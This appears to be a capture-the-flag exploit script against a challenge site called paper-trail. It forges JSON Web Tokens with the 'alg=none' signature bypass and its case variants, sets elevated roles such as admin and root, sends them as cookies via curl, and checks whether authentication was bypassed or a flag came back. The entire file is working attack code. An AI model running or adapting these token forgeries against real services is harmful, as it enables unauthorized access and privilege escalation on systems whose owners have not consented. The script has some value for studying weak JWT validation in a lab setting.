#!/usr/bin/env python3
"""Try JWT bypass attacks against paper-trail."""
import base64, json, subprocess, sys

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

def test_token(token, path='/drawer', label=''):
    r = subprocess.run(['curl', '-sL', f'{URL}{path}',
                        '-A', 'Mozilla/5.0',
                        '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=15)
    body = r.stdout
    if 'flag' in body.lower() or 'tjctf' in body.lower():
        print(f'  [{label}] === HIT FLAG ===')
        print(body[:1200])
        return True
    elif 'denied' in body.lower() or 'drawer stays shut' in body.lower():
        print(f'  [{label}] denied')
    elif 'paper-trail-office' in body or 'badge' in body:
        # Got past auth — check what we see
        m = body[body.find('panel'):body.find('panel')+1500] if 'panel' in body else body[:400]
        print(f'  [{label}] AUTH OK: {m[:300].strip()}')
        return True
    else:
        print(f'  [{label}] {body[:150].strip()}')
    return False

base_payload = {
    "iss":"paper-trail-office","aud":"paper-trail-visitors",
    "sub":"67181ec5e2442dee","name":"Alex","role":"visitor",
    "iat":1779007434,"nbf":1779007434,"exp":1799999999,
}

# Attack 1: alg=none
print('=== Attack 1: alg=none ===')
for role in ['admin','staff','clerk','auditor','archivist','owner','root','manager','none']:
    p = dict(base_payload); p['role'] = role
    h = {'alg':'none','typ':'JWT'}
    token = f"{b64url(h)}.{b64url(p)}."
    test_token(token, label=f'alg=none role={role}')

# Attack 2: alg=NONE (case)
print('\n=== Attack 2: alg=None variants ===')
for alg in ['NONE','None','noNe']:
    h = {'alg':alg,'typ':'JWT'}
    p = dict(base_payload); p['role'] = 'admin'
    token = f"{b64url(h)}.{b64url(p)}."
    test_token(token, label=f'alg={alg}')
